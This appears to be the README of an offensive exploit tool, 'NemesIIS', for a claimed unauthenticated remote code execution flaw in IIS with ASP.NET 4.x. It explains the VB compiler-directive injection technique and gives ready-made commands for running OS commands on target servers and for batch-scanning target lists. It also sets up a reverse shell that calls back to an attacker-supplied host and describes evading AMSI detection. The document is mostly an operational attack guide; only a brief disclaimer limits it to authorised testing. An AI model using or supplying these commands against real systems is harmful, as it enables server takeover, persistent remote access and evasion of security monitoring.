# NemesIIS - CVE-2026-142748

Unauthenticated remote code execution on IIS + ASP.NET Framework 4.x.

## Root cause

ASP.NET's runtime compilation pipeline writes the page's **physical file path** into VB compiler directives (`#ExternalSource`, `#ExternalChecksum`) without escaping. That path is derived from the request URL. An attacker injects VB source code through the URL path, and the compiler executes it during page compilation.

Three primitives make this exploitable:

| Primitive | Detail |
|---|---|
| **Padding** | `IsSuspiciousPhysicalPath` rejects paths shorter than 237 characters. The payload is padded with random characters to land in the 237-254 character acceptance window. |
| **Traversal** | A `...` segment passes IIS URL validation but is folded to `..` by Windows path canonicalisation (`LegacyNormalizePath`), resolving the padded segment back to a real page. Alternatively, `..%20` is trimmed to `..` by trailing-space removal. |
| **Injection** | The directive sits at type-member level, so `Shared Sub New` is a legal injection. A `#If P=0 / #Const P=1` preprocessor guard handles duplicate injection points. For markup-only pages (no `<script runat="server">`), a method-body payload variant is used automatically. |

## Requirements

- IIS with ASP.NET 4.x and **runtime compilation enabled** (the default).
- At least one `.aspx` page with `Language="VB"` and `Debug="false"` (the default).

## Usage

### Command execution

```bash
# Auto-discover a page and run whoami
python3 nemesiis.py -t 10.0.0.5 -c whoami

# Target a specific page
python3 nemesiis.py -t 10.0.0.5 -p Default.aspx -c "dir C:\\"

# HTTPS with a specific command channel
python3 nemesiis.py -t https://10.0.0.5 --channel header -c "ipconfig /all"

# Alternate traversal gadget
python3 nemesiis.py -t 10.0.0.5 --gadget dot-dot-space -c whoami

# Use the built-in 47-entry wordlist to find any exploitable page
python3 nemesiis.py -t 10.0.0.5 --wordlist built-in -c whoami

# Extract output from pages that discard it (exit code 3)
python3 nemesiis.py -t 10.0.0.5 -p page.aspx -c whoami --flush
```

### Reverse shell

One command - stager, listener, and shell handled internally:

```bash
python3 nemesiis.py -t 10.0.0.5 --revshell --lhost 10.0.0.1
python3 nemesiis.py -t 10.0.0.5 --revshell --lhost 10.0.0.1 --lport 4444
```

The shell payload compiles C# at runtime via `Add-Type` (`csc.exe`). AMSI does not hook `csc.exe` compilation output, so the compiled assembly loads without behavioural detection. Reconnects with 3-10s random jitter.

### Reconnaissance

```bash
# Probe which pages are injectable
python3 nemesiis.py -t 10.0.0.5 --probe

# Scan multiple targets
python3 nemesiis.py -T targets.txt -c whoami --json
```

### Custom VB injection

```bash
python3 nemesiis.py -t 10.0.0.5 -p page.aspx --vb-file payload.vb
```

The variable `c` (`HttpContext.Current`) is pre-defined. With `--flush`, `r` (`c.Response`) is also available. ASCII `"` is auto-converted to Unicode curly quotes (VB normalises them back). Characters `\ / : * ? |` must use `Chr(N)` - for example `Chr(92)` for `\`.

## Options

| Flag | Default | Description |
|---|---|---|
| `-t`, `--target` | -- | Target: `host`, `host:port`, or `http[s]://host[:port]` |
| `-c`, `--command` | `whoami` | OS command to execute |
| `-p`, `--page` | auto | VB page to target |
| `--channel` | auto | `inline`, `query`, or `header` |
| `--mode` | `auto` | `vbpage`, `winsxs`, or `auto` |
| `--gadget` | `auto` | `triple-dot`, `dot-dot-space`, or `auto` |
| `--probe` | -- | List injectable pages |
| `--flush` | -- | Extract output from exit-code-3 pages |
| `--wordlist` | -- | `built-in` or path to a wordlist file |
| `--vb-file` | -- | Inject custom VB code from a file |
| `--revshell` | -- | Integrated reverse shell |
| `--lhost` | auto | Attacker IP for reverse shell |
| `--lport` | `4444` | Reverse shell listener port |
| `--proxy` | -- | `socks5://host:port` or `http://host:port` |
| `-T` | -- | File of targets for batch scanning |
| `--json` | -- | JSON output for batch scans |
| `--no-shell` | -- | Do not prefix the command with `cmd /c` |
| `--encoding` | `auto` | Decode command output with this code page |
| `--max-url-length` | `260` | Target's `maxUrlLength` setting |
| `--enumerate` | -- | IIS 8.3 short-name enumeration |
| `--depth` | `3` | Webroot depth below drive letter (3 = `C:\inetpub\wwwroot`) |
| `--winsxs-dir` | built-in | Explicit WinSxS directory name (repeatable) |
| `--max-query-length` | `2048` | Target's `maxQueryString` setting |
| `--stager-port` | random | HTTP port for reverse shell stager delivery |
| `--shell-timeout` | `120` | Seconds to wait for reverse shell callback |
| `--attempts` | `2` | Attempts per page and channel |
| `--timeout` | `30` | Socket timeout in seconds |
| `--seed` | -- | Seed the padding generator for reproducible requests |
| `-v` | -- | Verbose output |

Run `python3 nemesiis.py -h` for the full option list.

## Exit codes

| Code | Meaning |
|---|---|
| 0 | Command output returned |
| 1 | No exploitable page found |
| 2 | Invalid arguments |
| 3 | Payload executed, output discarded - re-run with `--flush` |

## What it detects

The tool identifies and skips non-exploitable targets with clear diagnostics:

- **Debug="true" pages** - incompatible directive signatures (BC30217)
- **C# pages** - `#line` uses ASCII `"` which is NTFS-forbidden (CS1578)
- **.ashx/.asmx handlers** - injection at compilation-unit scope (BC30001)
- **Markup-only pages** - detected and exploited automatically via method-body payload (BC30289)
- **Precompiled sites** - no runtime compilation occurs

## Limitations

- **VB pages only.** C# pages cannot be exploited (see above).
- **Debug="false" only.** Pages with `Debug="true"` are not exploitable.
- **URL budget.** The page path shares space with the payload in a 260-character URL. Deep directory paths or long page names need `--max-url-length`.
- **Command transport.** Characters `< > : " / \ | ? *` cannot travel inline; they are sent via query string or header channel automatically.
- **WinSxS traversal.** IIS may block physical path resolution outside the site root (configuration-dependent).

## Disclaimer

This tool is provided for authorised security testing and research only. Unauthorised access to computer systems is illegal. The author accepts no liability for misuse.
